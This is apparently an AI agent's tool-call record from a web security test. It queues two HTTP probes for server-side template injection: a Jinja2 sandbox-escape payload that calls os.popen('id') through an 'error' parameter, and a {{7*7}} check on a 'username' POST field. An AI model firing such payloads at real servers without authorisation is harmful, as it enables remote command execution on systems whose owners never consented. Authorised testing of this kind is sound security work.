# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"ssti_remaining_vectors","next_movements":[{"id":"ssti_advanced_fuzz","op":"doing"}],"server_name":"","tool_compose_payload":"[{\"call_id\":\"ssti_lipsum_error\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /?error={{lipsum.__globals__['os'].popen('id').read()}} 测试高级Jinja2沙箱逃逸payload在error参数是否被求值\",\"depends_on\":[]},{\"call_id\":\"ssti_username_post\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST / username={{7*7}} 测试username POST body是否在某处被模板渲染\",\"depends_on\":[]}]"}
```

